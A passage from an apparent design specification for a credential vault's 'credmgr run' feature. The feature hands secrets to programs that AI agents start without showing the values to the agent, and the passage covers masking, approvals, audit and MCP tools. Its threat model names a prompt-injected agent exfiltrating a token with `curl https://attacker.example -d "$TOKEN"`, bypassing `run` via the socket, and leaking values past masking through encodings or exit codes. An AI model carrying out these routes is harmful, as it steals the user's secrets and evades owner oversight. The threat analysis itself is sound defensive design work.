and counts it as a cross-node denial (RUN-16); so `entry.use` is refused too. That refusal is pending the operator's
answer to 30's Q-6 (§9 Q-6 here).

### 3.3 How a value reaches the child

**RUN-8. Only the child, only through the channels named.** Values go into the child's environment block (passed to
`posix_spawn`/`execve`), a `0600` template file (RUN-4), the child's stdin (RUN-5) or an inherited pipe descriptor
(RUN-5). `credmgr run` never sets a value in its own environment (`std::env::set_var` is not called), never writes one
to its own stdout or stderr, never puts one in argv (world-readable in `ps`, `10_API_AND_MCP.md §2.2`), and never logs
one. Its in-memory copies are `Zeroizing` and wiped once the child has started (the environment block, once
`posix_spawn` returns; the template, once the file is written; the pipe payloads, once written).

### 3.4 Exactly what the child's environment contains

**RUN-9.** The child's environment is built, in this order:

1. `credmgr run`'s own environment;
2. minus `CREDMGR_TOKEN`, `CREDMGR_AGENT_TOKEN` and every variable whose value starts with `cmt_` or `cma_`
   (a bearer, ADR-164), **always**. There is no opt-out (an earlier draft's `--keep-env` is removed): a caller that
   wants a child to hold its bearer already holds it and can start that child itself, without `run`; `run` adding the
   exception would only make the confused-deputy route of T-6 one flag away;
3. every variable whose value was a reference, replaced by its resolved value (RUN-1);
4. plus `--env-file` and `-e` variables (RUN-2, RUN-3), resolved;
5. plus one `VAR=<path>` per `--template` (RUN-4);
6. plus `CREDMGR_RUN=1`, so a child can tell it runs under `run` (it carries no secret).

A token can still reach a child only the way any secret can: as a vault entry named by a reference. Nothing else is
added; `credmgr run` does not read or forward `CREDMGR_VAULT_DIR` specially (it stays if it was inherited; it is a
path, not a secret).

### 3.5 What the caller gets back

**RUN-10. Exit status and output.** The caller gets the child's exit status (RUN-15) and the child's standard output
and error, which `credmgr run` relays.

**RUN-11. Output masking, on by default.** While masking is on, the child's stdout and stderr are pipes (not the
terminal), and `credmgr run` relays them with every occurrence of each injected value replaced by
`[masked:<NAME>]` (`NAME` being the variable, `stdin`, `fd3` or the template variable). What is matched, exactly: the
value's bytes; its percent-encoded form (RFC 3986, upper-case hex); its JSON-string-escaped form. Matching is done on
a stream with a carry buffer of `max_len - 1` bytes, so an occurrence split across two reads is still found. A value
shorter than 6 bytes is not masked (it would mask ordinary output); `run` says so once on its own stderr, naming the
variable. `--no-mask` turns masking off and lets the child inherit the terminal directly (needed by interactive
programs that check `isatty`).

**Limits, stated plainly:** masking does not see a value that the child prints transformed (base64 or base64 of a
substring, hex, reversed, one character per line, split across lines or interleaved with other output, compressed,
encrypted, partly), written to a file the caller then reads with its own shell, sent over the network, committed to a
git repository, handed to another process, encoded in the exit status (eight bits per run, returned to the caller by
RUN-15) or in timing, or printed by a grandchild that does not write through these two pipes; and with `--no-mask` it
does nothing. Masking prevents the common accident (a program that echoes its configuration, a stack trace that prints
an environment); it does not contain a program that wants the value out, and nothing in `run` can.

**RUN-12. What `use` promises and what it does not.** `use` promises that no MCP tool answer carries the value, that no
op other than `entry.use` releases it to a `use`-only caller, and that `credmgr run` itself never prints it. It does
**not** promise that the agent cannot obtain the value: an agent that can run commands as the user can call
`entry.use` over the socket itself (T-8), run a child that prints or sends the value anywhere, and read the template
file while it exists (§6).

### 3.6 Signals, timeouts, approval and presence

**RUN-13 (signals and timeouts).** The child runs in `credmgr run`'s process group, so the terminal's SIGINT and
SIGQUIT reach it directly; `run` ignores those two while the child lives. SIGTERM, SIGHUP, SIGUSR1, SIGUSR2 and
SIGWINCH received by `run` are forwarded to the child. `--timeout DURATION` (no default): when it passes, `run` sends
SIGTERM, waits 10 seconds, sends SIGKILL, cleans up and exits 124. `--wait DURATION` (default 120 s, at most 600 s)
bounds how long `run` waits for an approval (RUN-14) before exiting 125 with `approval_pending`.

**RUN-14. When a run needs the owner.** The security level of the node that holds each entry decides, for an agent
caller (ADR-140; the owner's login is never held):

| Level | `use` of low/medium | `use` of high/critical | `?totp` code |
|---|---|---|---|
| Open | at once | at once | at once |
| Guarded | at once | waits for the owner; the owner may answer **Allow once** or **Allow until the vault locks** (session memory, below) | at once |
| Strict | waits, every time | waits, every time | refused (`node_access_denied`, rule `L1`) |

"This requester" is the approval request key of `crates/brokerd/src/ops.rs:1250-1263` (an agent token's public id;
otherwise the node plus a digest of the presented token). **Session memory** exists only when the owner chose **Allow
until the vault locks** on the approval sheet; it is held in the broker's memory, keyed by (requester, node, entry),
and dropped at every vault lock, at a node lock of that node, at restart, when the token is revoked, and at most 8 hours
after it was granted. It is **offered only to an agent-token requester**: a token-less caller's key is its node plus a
hash of "no token" (`ops.rs:1250-1258`), shared by every process in that folder, so remembering it would let any
process there ride one approval; such callers get **Allow once** only. What session memory gives away, stated on the
sheet: *"Until the vault locks, this agent can use this secret in any command, without asking again."* The command
shown is the first command's claim (T-7); later commands are not shown before they run (they are audited, RUN-17). A
benign first command followed by a hostile one is exactly what **Allow until the vault locks** permits, which is why
it is an explicit choice and never the default. Recommended over asking every time because a test loop that asks the
owner for every run trains the owner to approve without reading; the rejected alternatives are ADR-140's per-reveal
rule copied unchanged (no memory at all) and memory granted silently by the first approval (the earlier draft). The
time-boxed, command-bound alternative is open question Q-2, and it cannot bind the command (T-7).

**The approval itself** reuses approval-on-demand (ADR-042, ADR-088, ADR-173): `entry.use` answers
`approval_pending` with a request id; `run` prints one line to stderr (`waiting for the owner to approve the use of
<n> secret(s) (request rq_…)`) and repeats the identical request every 2 seconds until approved, denied or `--wait`
passes. One approval covers the whole request (all its items) and only that request: it is bound to the requester key
and to the exact list of (node, entry, field, modifier) items, so a retry that asks for anything else is a new
request. It is staged as ADR-079 stages a reveal (decrypted at
the decision, handed over once, zeroised on every exit path), except that a `?totp` item is never staged as a seed:
the decision stages the code, computed at decision time, and if the code's 30-second step has passed when the retry
arrives, the retry recomputes nothing and is answered `approval_denied` (`expired`) so the agent asks again.
A locked vault: the approval waits on the Lock screen and is decided with the unlock factors (ADR-088); a wholly
locked live vault records it as ADR-088 does. Approving from a login needs a presence proof where one is enrolled
(ADR-173 item 6).

**What the owner sees** (Lock screen, notification text per ADR-173, the approvals list, `credmgr approvals`):

> An agent (token “ci”, a_7c31…, project acme) wants to **use** 2 secrets in a command it starts:
> • stripe-live › secret · • acme-db › password
> Command (as the requesting program reports it): `npm run deploy -- --prod`
> Working folder: `~/work/acme`

The command line is the client's claim (§6, T-7) and is labelled so; it is stripped of control and invisible
characters and cut at 240 characters. The working folder is the broker's own reading of the peer (`peer.rs`). The
notification itself carries only the project label, as ADR-173 item 3 requires.

**Confirm before showing secrets (K-24, ADR-150).** For a caller that is not an agent, `entry.use` is gated exactly as
`entry.reveal` is (same sensitivity bands, checked last, after the answer is built). Otherwise the owner's own
`credmgr run -- sh -c 'echo "$X"'` would show a value the policy holds back. This extends ADR-174 item 29's scope
("reveals and copies") to `use` and is recorded as such. Agents are not asked, as for a reveal.

### 3.7 Exit codes

**RUN-15.**

| Exit | Meaning |
|---|---|
| child's status | the child exited normally |
| 128 + N | the child was killed by signal N (the shell convention) |
| 124 | `--timeout` passed; the child was stopped |
| 125 | `credmgr run` refused or failed **before the child started**: a broker refusal (the wire code is printed on stderr: `credmgr run: refused: capability_not_held (use) at reference 2`), a parse error, `approval_denied`, `approval_pending` after `--wait`, a broker that does not answer, a template error |
| 126 | the command was found and cannot be executed |
| 127 | the command was not found |

With `--json-errors`, a 125 also prints one JSON object on stderr: `{"error": "<wire code>", "reference": <index or
null>, "message": "…"}`. No child is started unless every reference resolved: a run never starts with some secrets
missing.

### 3.8 Rate limits and the anomaly alarm

**RUN-16.** A `not_found` or `node_access_denied` answer to a reference into a node the caller cannot reach counts as
a cross-node denial in the existing limiter (`rate_limit.rs:33-43`), so five in ten minutes raise
`anomaly.cross_node_denials` and the owner's unseen-alarm count (ADR-156 item 2). New: more than 100 items resolved by
one requester in 10 minutes raises `anomaly.use_burst` once per window (recorded, counted as unseen, never blocking);
more than 600 in 10 minutes is refused `rate_limited` with `retryAfterSeconds`. One `entry.use` request carries at most
64 items.

### 3.9 The audit record

**RUN-17.** `entry.use` appends **one record per resolved item** (the generic per-request record is not also written
for this op, as ADR-175 item 2 skips passive polls): `action: "entry.use"`, `node_id`, `entry_id`, `decision`, and
`detail` = `fields=<field ids>; form=<name|id|number>; totp=<yes|no>; claimed_cmd=<basename of argv[0], ≤ 64 chars>;
claimed_argv=sha256:<first 16 hex of SHA-256 of the NUL-joined argv>; approval=<none|once|session>`. The two
`claimed_` values are what the client sent in `purpose` and are labelled as claims in every view of the record (T-7);
there is no `via=run` field, because the broker cannot know which client sent the request (§6.2). `argv0` is stripped
of control and invisible characters before it is written. A refused request appends one record with the
error tag. Recommended: the basename and a digest, not the command line, because a command line can hold hostnames,
paths and occasionally a secret someone typed, and the audit trail is plaintext (`03_DATA_MODEL.md §9`); the digest
still lets the owner correlate repeated runs of one command. Rejected: the full command line (privacy), nothing at all
(the owner could not tell a deploy from a `printenv`). The response's `audit` names the first record.

### 3.10 TOTP

**RUN-18.** Codes yes, seeds never (R-10). `OTP=cmref:acme/github/otp?totp credmgr run -- ./login.sh` gives the child
the current code. A code close to the end of its step is still handed over; `validForSeconds` is not exposed to the
child.

### 3.11 A locked vault

**RUN-19.** `entry.use` on a locked vault or node takes the approval path (RUN-14) for a target that would be
reachable unlocked, and is an ordinary denial otherwise (as `ops.rs:4613-4637` decides for `entry.reveal`). `run`
waits as in RUN-14. No value is ever resolved by a client, and a locked vault never resolves one without the owner.

---

## 4. Broker operations

Five new ops (111 → 116). No new wire error code from this document: the wire codes of `10_API_AND_MCP.md §1.3` (28 today, 30 after the foundation designs add `vault_format_unsupported` from 31_FORMAT_VERSIONING_AND_UPGRADE.md and `rollback_refused` from 29_DEVICE_KEY_AND_COUNTER_ANCHOR.md) cover every answer.

### 4.1 `entry.refs` — agent-callable (MCP `credmgr_refs`)

```jsonc
// → params
{ "node": "n_3f9a01bc2d4e" /* optional: one node; absent = every node the caller can list */ }
// ← value
{ "refs": [
    { "node": "n_3f9a01bc2d4e", "nodeLabel": "acme", "entry": "e_4f2a7c10b9d1", "name": "stripe-live", "number": 1042,
      "cmref": "cmref:acme/stripe-live", "cmrefId": "cmref:n_3f9a01bc2d4e/e_4f2a7c10b9d1",
      "fields": [ { "id": "f_1a2b3c4d", "label": "secret", "totp": false,
                    "cmref": "cmref:acme/stripe-live/secret" } ],   // only when the caller holds read
      "fieldCount": 2,
      "usable": true,             // the caller holds use (or reveal) on it
      "approval": "ask"           // "none" | "ask" (Guarded) | "always" (Strict) | "refused" (§3.6), for this caller
    } ],
  "truncated": false }
```

Capability `list` (per node, filtered like `search`: `ops.rs:4527-4590`). Rows only for entries the caller may list;
`privateNames` nodes contribute nothing to a non-owner (R-13); `number` is omitted until R-12's precondition holds;
at most 500 rows. Never a value. Agent-reachable: `mcp`.

### 4.2 `entry.use` — meant for `credmgr run`; no MCP tool, ever

```jsonc
// → params
{ "items": [ { "ref": "cmref:acme/stripe-live/secret", "as": "STRIPE_KEY" },
             { "ref": "cmref:acme/github/otp?totp", "as": "OTP" } ],
  "purpose": { "argv0": "npm", "argvSha256": "<64 hex>", "commandLine": "npm run deploy -- --prod" } }
// ← value
{ "values": [ { "as": "STRIPE_KEY", "node": "n_3f9a01bc2d4e", "entry": "e_4f2a7c10b9d1", "field": "f_1a2b3c4d", "value": "…" },
              { "as": "OTP", "node": "n_3f9a01bc2d4e", "entry": "e_9b00aa21c3f0", "field": "f_77e0c1d2", "value": "482913" } ] }
```

Capability `use` on each item's node (or entry, through an entry grant), resolved with `resolve_for_entry`
(`ops.rs:1643-1662`) at `Capability::Use`. Order per item: parse (R-11), reachability and `token_confined_away`
(`ops.rs:1067-1074`), capability, R1 → approval, security level (§3.6), the node's second factor
(`second_factor_gate`, `GateKind::Reveal`), open, field (R-8 to R-10), confirm-before-showing last for a non-agent.
All items succeed or the request answers the first refusal; no partial value list. `as` is echoed (≤ 64 chars,
`[A-Za-z_][A-Za-z0-9_]*`); `commandLine` is used only in the approval text and never stored (RUN-17). Errors:
`malformed_request`, `not_found`, `capability_not_held`, `node_access_denied` (rules R8, `L1`), `approval_pending`,
`approval_denied`, `two_factor_required`, `confirmation_required`, `vault_locked`, `node_locked`, `rate_limited`.
Agent-reachable: a new class `executor` in `docs/help/ops.json` ("callable by any caller holding `use`; meant for
`credmgr run`, which hands values to a child process; never an MCP tool"); `tools/gen_help.py` learns the class.
**What "executor" does and does not enforce.** It is a classification for the MCP registry and the help text, not an
access rule: the broker has no way to tell `credmgr run` from any other local program speaking the socket protocol
(§6.2), so `entry.use` answers whichever process sends it, with the value in the answer. What is enforced is the
capability (`use`), the approval rule (RUN-14), the rate limits (RUN-16), the audit record per item (RUN-17), and that
no MCP tool maps to the op (§5.5). A future verified executor (§6.2) is what would turn the class into an access rule.

### 4.3 `access.request` — agent-callable (MCP `credmgr_request_secret`)

```jsonc
// → params: one of
{ "kind": "use",     "ref": "cmref:billing/stripe-live", "reason": "deploy needs the live key" }
{ "kind": "missing", "name": "SENTRY_DSN", "node": "n_3f9a01bc", "reason": "error reporting for the web app" }
// ← value (identical whether or not the reference names anything)
{ "request": "ar_5d1c…", "status": "waiting", "expiresIn": 86400,
  "message": "The owner will see this request. Nothing changes until they act." }
```

Capability `list` (an agent with no capability is refused `capability_not_held` before anything is read, ADR-155
amendment item 1). Refused `capability_not_held` (`list`) also to the token-less Global / `list` fallback (no token,
no project folder, or `vault.folderScope = recognise`): that caller has no identity the owner could grant anything to,
and letting it file would let any process on the account fill the queue. The reference is **not resolved** at filing: the broker stores the text, so a request for another
project's entry and for nothing look the same (I-41). `reason` and `name` are untrusted text: control, format and
invisible characters refused (the ADR-164 N-3 rule), at most 200 and 64 characters. A request is held in memory,
expires after 24 hours, is not dropped at lock (it holds no value), is dropped at restart; at most 20 waiting per
requester and 100 in all (`rate_limited` beyond). It never changes policy: a request whose effect would be to widen
the caller's own node (`agentSecrets`, `agentAccess`) is refused `capability_not_held` (`admin`), as ADR-155's
amendment item 3 refuses it on the switchboard. Each filing is audited (`access.request`, no reason text).

### 4.4 `access.request_list` and `access.request_decide` — owner only

`access.request_list {}` → `{ "requests": [ { "id", "kind", "ref" | "name", "node", "reason", "requester":
{ "node", "agentToken": {id, label} | null, "cwd" }, "created", "expiresAt",
"resolvesTo": { "node", "entry", "name" } | null } ] }` — the owner sees whether the reference names a real entry.

`access.request_decide { "request": "ar_…", "decision": "deny" | "dismiss" }` → `{ "request", "status" }`. Approving
is **not** done here: the owner approves by creating the grant, `grant.create` with a new optional
`"request": "ar_…"` parameter that links and closes the request once the grant is made, so the second factor and
presence gate stay in one op (ADR-172, ADR-174 item 5). For a `missing` request the owner adds the entry
(`entry.create`) and dismisses. Both ops: owner login only (refuse `Origin::Agent` first), `admin` on Global; on
`FORBIDDEN_OPS`.

### 4.5 Changes to existing ops

`whoami` adds `agentSecrets` and `canUse` / `canSee` per reachable node, and, for an agent-token caller only,
`agentToken: {id, label}` (the public id, never the bearer; the same shape `settings.list` already returns,
`crates/brokerd/src/ops/switchboard.rs:645`), so an agent can pass it to `credmgr run --agent`. `node.policy` accepts `agentSecrets`
(widening needs presence). `node.create` writes it (U-13). `grant.create` accepts `use` and `request`.
`agent.token_issue` accepts `use`. `entry.reveal` / `totp.code` apply U-9 and U-14. `graph.snapshot` reports each
node's `agentSecrets` to the owner. `vault.status` (owner) counts waiting `access.request`s as `secretRequests`.

### 4.6 Rows for the index, the help file, the bridge and the matrix

**18_ENDPOINT_INDEX.md** (`18_ENDPOINT_INDEX.md §1.2` for the entry ops, `§1.7` for the requests, `§3`, `§4`):

| V1 | V2 op | Status text to add when built |
|---|---|---|
| — | `entry.refs` | `list`; references and names, labels only with `read`; MCP `credmgr_refs` |
| — | `entry.use` | `use`; values to `credmgr run`'s child only; never an MCP tool; one audit record per item |
| — | `access.request` | `list`; queued for the owner, never resolves the reference; MCP `credmgr_request_secret` |
| — | `access.request_list` / `access.request_decide` | owner only; approve by `grant.create {request}` |

**`docs/help/ops.json`:** `entry.refs` `{capability: list, agent_reach: mcp}`; `entry.use` `{capability: use,
agent_reach: executor}`; `access.request` `{capability: list, agent_reach: mcp}`; `access.request_list` and
`access.request_decide` `{capability: admin, agent_reach: human_only}`.

**Tauri bridge** (`apps/desktop/src/lib/bridge.ts`, table rows; none carries a bearer or a value):
`entry_refs` (for "Copy reference"), `access_request_list`, `access_request_decide`; `grant_create` gains `request`;
`node_policy` gains `agentSecrets`. **No bridge command for `entry.use`**: the app does not run commands.

**Screens.** (a) The node inspector's "agents here" control gains "Agents can **use** secrets without seeing them" /
"Agents can **see** secrets" (the second needs Touch ID). (b) Entry detail: **Copy reference** (name form; a menu for
the id form). (c) A **Requests** list under Agents: each request with the agent's words labelled "the agent's words",
what it resolves to, **Grant use…** (opens the grant dialog pre-filled: entry target, scope `use`, 30 days, the
request id) and **Deny**. (d) The approval sheet shows the §3.6 text. (e) Settings › Agents: the vault default for new
projects (`vault.newNodeAgentSecrets`).

**Endpoint matrix** (`scripts/endpoint-matrix.py`), a new section: an owner login, a use-only agent token, a
reveal agent token and a cwd agent each call `entry.refs`, `entry.use` (own node, Global, another project, a private
node by name and by id, a TOTP seed with and without `?totp`), `access.request` (real and invented references:
byte-identical answers), `access.request_list`/`decide` (agents refused); the all-secrets plaintext invariant must find
no value in any answer except `entry.use`'s `values`.

---

## 5. The MCP surface

### 5.1 `credmgr_refs`

Maps to `entry.refs`. Description, verbatim:

> Lists the secrets you may use, as references (`cmref:…`), with entry names and, where you may read them, field
> labels. Never returns a value. A reference is not a secret: put it in an env file, a template or a command. To give a
> program a secret, run it with `credmgr run -- <command>` and set `NAME=cmref:…` in its environment; the program
> receives the value and you do not. Use the `cmrefId` form in files you commit to a public repository.

Schema: `{ node?: string }`.

### 5.2 `credmgr_request_secret`

Maps to `access.request`. Description, verbatim:

> Asks the owner for something you do not have: permission to use a secret you were refused (`kind: "use"`, with its
> `cmref:` reference) or a secret that does not exist yet (`kind: "missing"`, with a name and the node it belongs in).
> Say in one sentence what it is for. This only files a request: nothing changes until the owner acts, the answer does
> not tell you whether the secret exists, and asking again does not help. Carry on with other work.

### 5.3 `credmgr_get`, rewritten

`credmgr_get` stays registered and keeps mapping to `entry.reveal`: on a node whose `agentSecrets` is `reveal`,
agents may still see values (U-12). Its description becomes, verbatim:

> Shows a secret's value to you, which puts it into this conversation. Prefer not to: to give a program a secret, use
> `credmgr_refs` to find its `cmref:` reference and run the program with `credmgr run -- <command>`, which hands the
> value to the program without showing it to you. Use this tool only when you must read the value yourself. On a
> project that lets agents use but not see secrets it is refused, and the refusal says how to use the secret instead.
> Subject to the node's second factor, the lock state and the security level (a value may wait for the owner's
> approval).

`credmgr_whoami`'s description gains one sentence: "If your node says `agentSecrets: use`, you can use secrets
through `credmgr run` but not see them."

### 5.4 `credmgr_run`: not in 2.0.0

**Recommended: no MCP tool that runs commands.** Three reasons. (a) A local agent that can use `credmgr run` already
has a shell; the tool adds nothing for it. (b) A client without a shell (a desktop chat client) would gain arbitrary
command execution as the user **through the vault**: the vault's MCP server becomes the most powerful tool the model
has, and a prompt injection that reaches it runs code with secrets in reach. That inverts the airlock
(`17_AIRLOCK_AND_LLM.md §1`): the vault would be where an LLM's actions gain power, not where they are bounded. (c) The
tool's output (the child's masked stdout) returns into the model's context, where masking's limits (RUN-11) matter
most. **Rejected alternative:** a general `credmgr_run {command, args, env}` tool (ADR-153's list). **Deferred
alternative:** a tool bound to owner-defined run profiles (a named command template the owner writes, with the
argument slots it allows), which is ADR-153 phase 5's executor and needs its own design. Open question Q-1.

### 5.5 The forbidden list and I-13

- `FORBIDDEN_OPS` gains `entry.use`, `access.request_list`, `access.request_decide`. `entry.use` is the first op on the
  list that is **not** `human_only`: it is there because any tool mapping to it would put values into a model's
  context, i.e. a reveal by another name. **This needs a test change, not only a list change:**
  `the_forbidden_list_names_every_human_only_op` (`crates/mcp/tests/i13_tool_registry.rs:394-425`) asserts that every
  forbidden op that is a real op is `human_only` in `ops.json`, and `tools/gen_help.py --check` enforces the same.
  Both are amended to accept exactly two classes for a forbidden op, `human_only` and `executor`, and a new assertion
  requires every `executor` op to be forbidden (so the class cannot be used to slip an op out of the list).
- `FORBIDDEN_NAME_FRAGMENTS` gains `"_run"` and `"inject"`.
- I-13 gains `no_tool_maps_to_entry_use_or_runs_a_command` (asserts both) and
  `the_registry_is_exactly_the_reviewed_set_of_tools` moves to 24. Checked against today's 22 tool names
  (`crates/mcp/src/tools.rs:451-640`): none contains `_run` or `inject`, so the two new fragments break nothing.
- `10_API_AND_MCP.md §3.2` gains a bullet: **No value through use.** `entry.use` returns values to a process that
  injects them into a child; a tool that called it would hand them to the model.

---

## 6. Threat model

### 6.1 What moves

Before: an agent that may reveal **has** the value (in its context, its transcript, its provider's logs). After, on a
use-only node: the agent **can cause the value to be used** by a program it starts. The model never receives it from
the vault. Every attack below is an attack on that second position.

| # | Attack | Control | What is left |
|---|---|---|---|
| T-1 | A prompt-injected agent runs `credmgr run -- curl https://attacker.example -d "$TOKEN"` | Guarded/Strict approval shows the command as the client claims it (§3.6, T-7); the audit record per item (RUN-17); the use-burst alarm (RUN-16); the owner can set the node Strict | **None in general.** An agent that may `use` a secret may send it anywhere a command can reach. `use` defeats accidental exposure, not a hostile agent. |
| T-2 | A child dumps its environment (`env`, a crash report) | Output masking (RUN-11) on the two pipes | A dump to a file, a socket, or in a transformed encoding is not masked |
| T-3 | The agent reads the rendered template file while the child runs | `0600` file in a `0700` directory with a random name, deleted at exit and on signals (RUN-4) | Every process of the same user can read it while it exists; prefer `--fd`/`--stdin` |
| T-4 | The agent asks for a reference into another project | Resolution under the caller's identity; R8 before anything is opened; identical `not_found` for "no such" and "not yours" (R-11); counts as a cross-node denial (RUN-16); a token reaches only its node (ADR-164) | Nothing: this is the isolation the vault already enforces, now at reference granularity (I-41) |
| T-5 | Replay: a captured `entry.use` request sent again | There is nothing to replay that the caller could not send itself: the request carries no proof, only references, and is re-authorised in full each time; an approval is single-use, bound to the requester key and the exact item set, voided at lock | When the owner chose **Allow until the vault locks** (§3.6), the same agent token repeats uses until lock, by that choice |
| T-6 | Confused deputy: the agent writes a script and asks the owner to run it under the owner's login (`credmgr run` in the owner's terminal) | The owner's run resolves under the owner's login only if the token passes the process binding (30_TOKENS_AND_AGENT_SCOPE.md); the child never inherits the token (RUN-9); the audit trail names the command's basename and digest | If the owner runs an agent-written script with secrets the owner chose, the script has them. No vault control can tell a good script from a bad one |
| T-7 | The client lies about the command in the approval text | Labelled "as the requesting program reports it"; the working folder is the broker's own reading | The broker cannot verify the command until the executor is verified (§6.2) |
| T-8 | An agent with a shell bypasses `credmgr run` and calls `entry.use` directly over the socket | Same authorisation, same approvals, same audit as through `run` | It receives the values in its own process and can print them. This is why §6.3 does not claim the value never reaches the agent |
| T-9 | A committed number reference later names a different entry | Numbers refused until retired numbers are recorded (R-12) | — |
| T-10 | A reference reveals names in a public repository | The id form (R-3); `privateNames` (R-13) | Names in name-form references are as public as the file |
| T-11 | A `use`-only agent obtains a TOTP seed | `entry.use` never returns a seed; `?totp` gives a code (R-10) | — |
| T-12 | Masking used as an oracle (print guesses, see which get masked) | Masking replaces only exact injected values, and the child already holds them | Nothing new: the child has the value |
| T-13 | Time-boxed or session approvals reused for a different command, working directory or environment | Session memory is keyed by requester and entry, never by command (RUN-14), and the sheet says so; Q-2's command binding is refused as unenforceable (T-7) | A remembered approval covers every command of that requester until lock, by the owner's explicit choice |
| T-14 | A planted directory named like a stale template folder, holding a hard link or symlink to a user file, so that the sweep destroys it | The sweep only unlinks, never overwrites, never follows links, checks owner, mode and name (RUN-4) | Unlinking a planted hard link removes only that link |
| T-15 | `access.request` flooding the owner | Refused to the token-less fallback (§4.3); 20 waiting per requester, 100 in all; each request audited; a request changes nothing | A token-holding agent can fill its own 20 slots; the owner sees them grouped by requester |
| T-16 | An agent uses `credmgr run --agent` with another project's public id | The broker resolves under that token, which reaches only its own node; presenting it from another project's folder is refused (30 A-15), raises `anomaly.agent_token_workdir_mismatch` and counts as a cross-node denial (RUN-7a) | Any same-user process can read any token file (30 A-6, AR-8); `run` adds no capability beyond that file |

### 6.2 What would close T-1, T-7 and T-8 later

A verified executor: the broker hands values only to a peer whose code signature is the signed `credmgr` (or a
separate `credmgr-exec`), proven by the peer identity of 28_IPC_AND_PEER_IDENTITY.md, and that executor runs only
owner-defined profiles. That closes T-8 and T-7 for the executor, not for the child. Nothing on the same user account
closes T-1 for a command the owner allowed.

### 6.3 The security claim

> On a project set to let agents use secrets without seeing them, no CredMgr MCP tool returns a secret's value to an AI
> agent, and the vault refuses to show it to the agent through any operation except `entry.use`. That operation is
> meant for `credmgr run`, which passes the value to the program the agent starts (in its environment, a private
> temporary file or a pipe), never prints it, and masks exact copies of it in that program's output. In ordinary use
> this keeps secrets out of the model's context, its transcripts and its provider's logs. It does not stop an agent
> that is trying to obtain a secret: an agent that can run commands as you can call `entry.use` itself or start a
> program that prints, stores or sends the secret, and CredMgr cannot tell such a program, or such a caller, from a
> legitimate one. Every use is authorised by the broker under the agent's own scope, can be made to wait for your
> approval, and is recorded.

---

## 7. Compatibility and migration from 2.0.0-rc.3

- **Existing vaults:** no node changes (U-12). Every agent setup that works on rc.3 keeps working. A project created
  after upgrading is use-only (U-13); an agent there that calls `credmgr_get` gets U-14's refusal naming the route.
- **Per-project MCP config and `credmgr mcp`:** unchanged registration; the tool list grows by two. A client that
  caches tool descriptions sees the new `credmgr_get` text at its next `tools/list`.
- **Agent tokens issued on rc.3** keep their sets; tokens with `reveal` gain `use` by closure (U-3).
- **`CREDMGR.md`, the vault protocol prompt, `AGENT_CONTRACT.md`:** generated from
  `credmgr_core::agentcfg::vault_protocol_prompt` (ADR-143, ADR-146); the "How to read a credential" section of
  `17_AIRLOCK_AND_LLM.md §5` becomes "How to use a credential" and leads with references and `credmgr run`; reveal is
  described second, as the exception, and only when the node allows it. Rule 3 of the prompt ("reference it by NAME")
  becomes "reference it by `cmref:`". `AGENT_CONTRACT.md` §2 gains rows for `credmgr_refs`, `credmgr run` and
  `credmgr_request_secret`, and §5 a row for the U-14 refusal.
- **The app's first run and "what's new":** one card: "Agents can now use your secrets without seeing them. New
  projects work this way. Existing projects are unchanged until you switch them (each project's 'agents here')." With a
  link to the node inspector and the vault default.
- **Downgrade:** a registry with `agentSecrets: use` written by this build re-serialises differently in rc.3 (the
  field is unknown there and dropped), so rc.3 refuses it as tampered. Downgrade after creating a use-only node is not
  supported; 31_FORMAT_VERSIONING_AND_UPGRADE.md owns the version rule that must say so.
- **On-disk format changes, under 31_FORMAT_VERSIONING_AND_UPGRADE.md rule F4** (every change to the format snapshot
  moves the one vault format number, with a fixture; the snapshot's maximal instance holds every enum variant). All of
  these are **format-affecting**. Because ADR-177 item 2 puts S01 in 2.0.0, they belong to **format 3**, the one
  bump 2.0.0 makes (31 already lists `agentTokens`, `vault.folderScope` and `vault.loginBinding` there); any of them
  that slips past 2.0.0 needs a later bump of its own:

  | Change | Where on disk | Why format-affecting under F4 | Format |
  |---|---|---|---|
  | `NodePolicy.agentSecrets` (`"reveal"` \| `"use"`) | registry (V3), every node's policy | a new key path and enum | 3 |
  | `Capability::Use` inside a grant's `scope` (node and entry grants) | registry grants | a new enum variant in a serialised list | 3 |
  | `use` in an agent token's `caps` | registry `agentTokens` (30's durable tokens, already in format 3) | a new enum variant | 3 |
  | `vault.newNodeAgentSecrets` in `global.policy.appPrefs` | registry | a new settings key with its own value set; the meaning rule (F4, C3) applies even though `appPrefs` is a map | 3 |
  | `retiredRefHighWater` (R-12) | registry | a new key path | 3 if number references ship in 2.0.0; a later bump if the small variant (§8.3) is chosen |

  Wire-only, not on disk: the five ops, `whoami`'s new fields, the `purpose` object (never stored), the session memory
  and request queue (`access.request` waiting requests live in memory only, never on disk). The audit records use the
  existing record type with new `action` strings (`entry.use`, `access.request`); the record's shape is unchanged, so
  they are **not** format-affecting.
- **Other platforms.** Nothing here assumes a platform beyond macOS for 2.0.0. On Windows, under 32 §3's fail-closed
  rule, a missing mechanism (no cwd for folder scope, no process table for the binding) is a named refusal and the
  binaries refuse to start rather than run without it; `credmgr run`'s POSIX parts (`posix_spawn`, inherited pipe
  descriptors, signal forwarding) are behind the same seam and are not promised there.
- **Documents that become wrong when this is built** are listed in the Connections table.

---

## 8. Tests and work breakdown

### 8.1 Tests

- **Core:** U-17 (`use_matrix.rs`), U-18 (P12-P15); `cmref` unit tests: every grammar production, each refusal,
  percent-encoding round trip, limits, case of the scheme, the `totp` modifier, a 10,000-case property that `parse`
  is total and that `format(parse(x)) == canonical(x)`.
- **Broker:** `crates/brokerd/tests/use_without_reveal.rs`: each row of U-8 through the real dispatcher; approvals per
  §3.6 (Allow once; Allow until the vault locks for a token only, dropped at lock and after 8 h; never offered to a token-less caller; Strict every time); a locked vault; confirm-before-showing for the
  owner; audit records per item with no value, label or command line; rate limits and `anomaly.use_burst`; `entry.refs`
  filtering and labels only with `read`; `access.request` lifecycle and `grant.create {request}`; the upgrade golden
  (an rc.3 registry loads, verifies and keeps `reveal`).
- **Isolation (new, after I-32):**
  - **I-40** A use-only agent receives no value from any op it can call **except `entry.use`**, and no MCP tool answer
    carries a value (sweep of every agent-reachable op and every registered tool).
  - **I-41** A reference into another project and a reference to nothing get byte-identical answers from `entry.use`,
    `entry.refs` and `access.request`.
  - **I-42** `entry.use` never returns a TOTP seed, by any reference form or modifier.
  - **I-43** `reveal` ⇒ `use` and `use` ⇏ `reveal` through cwd scopes, agent tokens, project logins and grants.
  - **I-44** A `privateNames` node: no `entry.refs` rows for a non-owner; name and number forms `not_found`; id form
    resolves.
  - **I-45** An agent-token caller cannot use `credmgr run` (or `entry.use` directly) to reach a reference outside its
    token's node, Global included, and its denial is audited under the token's public id.
